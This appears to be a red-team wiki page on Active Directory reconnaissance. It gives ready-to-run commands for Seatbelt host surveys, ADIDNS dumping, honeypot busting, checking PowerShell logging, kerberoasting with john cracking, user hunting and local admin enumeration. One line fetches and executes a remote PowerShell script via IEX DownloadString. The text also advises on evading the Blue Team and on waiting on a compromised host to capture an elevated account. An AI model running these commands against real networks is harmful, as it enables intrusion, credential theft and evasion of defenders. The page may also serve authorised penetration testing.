# Environment Discovery

# - [Situational awareness](#EnvironmentDiscovery-Situationalawareness) - [Seatbelt](#EnvironmentDiscovery-Seatbelt) - [ADIDNSDump](#EnvironmentDiscovery-ADIDNSDump) - [csvde](#EnvironmentDiscovery-csvde) - [Bust honeypots](#EnvironmentDiscovery-Busthoneypots) - [Discover PowerShell defenses](#EnvironmentDiscovery-DiscoverPowerShelldefenses) - [Recon fundamentals](#EnvironmentDiscovery-Reconfundamentals) - [DNS using LDAP](#EnvironmentDiscovery-DNSusingLDAP) - [Discover SPNs (and kerberoast)](#EnvironmentDiscovery-DiscoverSPNs(andkerberoast)) - [Group policy](#EnvironmentDiscovery-Grouppolicy) - [User hunting](#EnvironmentDiscovery-Userhunting) - [Find admins](#EnvironmentDiscovery-Findadmins) - [Invoker-UserHunter](#EnvironmentDiscovery-Invoker-UserHunter) - [Local Administrator Enumeration](#EnvironmentDiscovery-LocalAdministratorEnumeration) Situational awareness

## Seatbelt

Seatbelt is a C# project that performs a number of security oriented host-survey "safety checks" relevant from both offensive and defensive security perspectives.

It can be invoked with the “full” argument which will cause the tool to perform all the checks it is capable of doing, while you can force just specific tests when passing the checks names as subsequent arguments (Case sensitive!)

```
SeatBelt.exe all
SeatBelt.exe CredFiles, Patches
```

Some interesting checks that can be performed from a situation awareness perspective are:

- TokenGroupPrivs: Current process/token privileges
- UACSystemPolicies: Checks querying the registry
- PowerShellSettings: Powershell versions and security settings
- AuditSettings: Audit settings via the registry
- WEFSettings: Windows Event Forwarding Settings
- SysmonConfig: Sysmon configuration from the registry
- NonstandardServices/NonstandardProcesses: Services with file info not containing Microsoft
- InternetSettings: Includes proxy config
- LapsSettings: Check for settings if installed
- FirewallRules: Deny firewall rules
- AntiVirus: Uses WMI Queries
- InterestingProcesses: Checks for defensive products and admin tools
- Patches: Installed patches (WMI).

## ADIDNSDump

[ADIDNSDump](https://github.com/dirkjanm/adidnsdump) is a great tool to gain an overview of hosts in an environment as it will allow you to extract all hostnames and map them to their associated IP address. This tool is especially useful when communicating over a SOCKS proxy. For further information on this technique and tool please refer to Dirk's [original blog post.](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)

The ADIDNSDump tool can be installed as follows:

```
pip install git+https://github.com/dirkjanm/adidnsdump#egg=adidnsdump
```

The syntax to perform a dump of the ADIDNS records is as follows:

```
python3 dnsdump.py -u CYBERCX\\user -p Password1 AD.CYBERX.LOCAL
```

The following command will create a records.csv file which will contain the results.

## csvde

csvde.exe — Imports and exports data from Active Directory Lightweight Directory Services (AD LDS) using files that store data in the comma-separated value (CSV) format

Old-school reconnaissance: <https://www.computerperformance.co.uk/logon/csvde-secrets/>

# Bust honeypots

<https://github.com/JavelinNetworks/HoneypotBuster/blob/master/Invoke-HoneypotBuster.ps1>

# Discover PowerShell defenses

Make sure PowerShell can be used either from the command line or Unmanaged before abusing it extensively. If the initial access was accomplished via a social engineering campaign, be aware that the use of PowerShell in certain non-technical departments will definitely alert the Blue Team.

Identify available PowerShell engines:

```
reg query HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\PowerShell\1\PowershellEngine /v PowershellVersion
reg query HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\PowerShell\3\PowershellEngine /v PowershellVersion
Get-ItemPropertyValue HKLM:\SOFTWARE\Microsoft\PowerShell\*\PowerShellEngine -Name PowerShellVersion
```

Identify PowerShell logging:

```
reg query HKEY_LOCAL_MACHINE\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKEY_LOCAL_MACHINE\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKEY_LOCAL_MACHINE\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Available Common Language Runtime (CLR) Versions:

```
dir %WINDIR%\Microsoft.Net\Framework\ /s /b | find "System.dll”
[System.IO.File]::Exists("$env:windir\Microsoft.Net\Framework\v2.0.50727\System.dll")
[System.IO.File]::Exists("$env:windir\Microsoft.Net\Framework\v4.0.30319\System.dll")
```

Consider alternatives like PywerView

# Recon fundamentals

## DNS using LDAP

To identify machines inside the domain or do reverse lookups via LDAP, we would execute the following AD PowerShell module commands inside our testing domain.

```
get-adcomputer –filter * -Properties ipv4address | where {$_.IPV4address} | select name,ipv4address
get-adcomputer -filter {ipv4address -eq 'IP'} -Properties Lastlogondate,passwordlastset,ipv4address
get-adcomputer -filter {name -like '*'} -Properties Lastlogondate,passwordlastset,ipv4address
```

## `Discover SPNs (and kerberoast)`

```
Get-DomainUser -spn -properties samaccountname, serviceprincipalname
Invoke-Kerberoast "samaccountname" | fl
john hashes.txt --wordlist=passwords.lst

Get-ADComputer -filter {ServicePrincipalName -Like "*" } -Properties OperatingSystem,OperatingSystemVersion,OperatingSystemServicePack,PasswordLastSet,LastLogonDate,ServicePrincipalName,TrustedForDelegation,TrustedtoAuthForDelegation

# Another example of how to perform SPN scanning is Sean Metcalf’s Find-PSServiceAccounts.
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PyroTek3/PowerShell-AD-Recon/master/Find-PSServiceAccounts');Find-PSServiceAccounts
```

## Group policy

We can also discover all group policies in an organization. By default, all authenticated users have read access over them. By analyzing group policies we can see if there’s a domain PowerShell logging policy, a full auditing policy and configurations like “prevent local account at logon”, “add server admin to local administrator group”, an EMET configuration, an AppLocker configuration etc.

To discover all group policies inside a domain, we would use the following PowerView command.

```
Get-NetGPO | select displayname,name,whenchanged
```

# User hunting

The windows executable qwinsta can be used to enumerate sessions on a remote host:

```
C:\>qwinsta /server:CYBERCX-DC1.LOCAL
```

The above qwinsta command will list all user sessions on the CYBERCX-DC1.LOCAL host. Additionally qwinsta can be used to to look for specific users on hosts by supplying the targets username.

A method for user hunting from an unprivileged context is remote session enumeration (NetSessionEnum API using query level 10).

Powerview implementation is Get-NetSession

`net session`  does not have remote option. However, `netsess.exe`  does.

Standard user hunting steps:

1. Enumerating users with homedirectory, scriptpath, or profilepath set with `Get-Domain FileServer`
2. Enumerating domain controllers: `Get-Domain Controller`
3. Enumerating and DFS servers: `Get-DomainDFSShare`
4. Running session enumeration against each: `Get-NetSession`
5. Meta-function: `Find-DomainUserLocation`

## Find admins

```
Get-NetGroupMember 'Domain Admins' -Recurse
```

We can also perform more complex queries during user hunting. For example, request for all the members of “Domain Admins” and then tokenize every display name in order to re-query for all users that match that pattern. Why is that?

```
Get-NetGroupMember -GroupName 'Domain Admins' -FullData | %{ $a=$_.displayname.split(' ')[0..1] -join ' '; Get-NetUser -Filter "(displayname=*$a*)" } | Select-Object -Property displayname,samaccountname
```

When we dump an AD schema, we try to figure out a linkable pattern for administrators who have multiple accounts. It is not uncommon that someone has an elevated account and a non-elevated account. This is why we want to try and find what are the non-elevated accounts for an interesting user and then hunt for where they’re logged in.

If we compromise the identified machine, sit there and wait until the target logs in with his elevated account, we can compromise this elevated account.

## Invoker-UserHunter

Invoke-UserHunter is a very interesting PowerView command. It queries the domain for all the computer objects and then for each computer it utilizes the native API calls we mentioned previously to enumerate logged users. What is interesting about Invoke-UserHunter is an option it has, called stealth.

```
Invoke-UserHunter -Stealth -ShowAll
```

The default Invoke-UserHunter is not safe from a red team perspective, as opposed to Invoke-UserHunter -Stealth. If we are just making LDAP queries to the DC and talking to a handful of servers that everyone talks to, this behavior is quite difficult to get picked up.

![](17ef6ccc91bf9e5ff54953d9bcca8bb2daf8102e497d9d26bc3eeaa032726c19)

## Local Administrator Enumeration

Windows OS allows\* any basic domain user (authenticated) to enumerate the members of a local group on a remote machine. We can accomplish this in two ways, using:

- WinNT service provider, a service provider we can use with ADSI accelerators that allows enumeration of local  
  groups and users across the network.
- NetLocalGroupGetMembers Win 32 API call, which doesn’t result in the same amount of information, but it tends to be much faster, since it leverages native Windows functionality.

Retrieve the members of the 'Administrators' local group on a specific remote machine, using the WinNT service provider.

```
([ADSI]'WinNT://storm/Administrators').psbase.Invoke('Members') | %{$_.GetType().InvokeMember('Name', 'GetProperty', $null, $_, $null)}

Get-NetLocalGroup -ComputerName storm
Get-NetLocalGroup -ComputerName storm -Recurse
```

```

```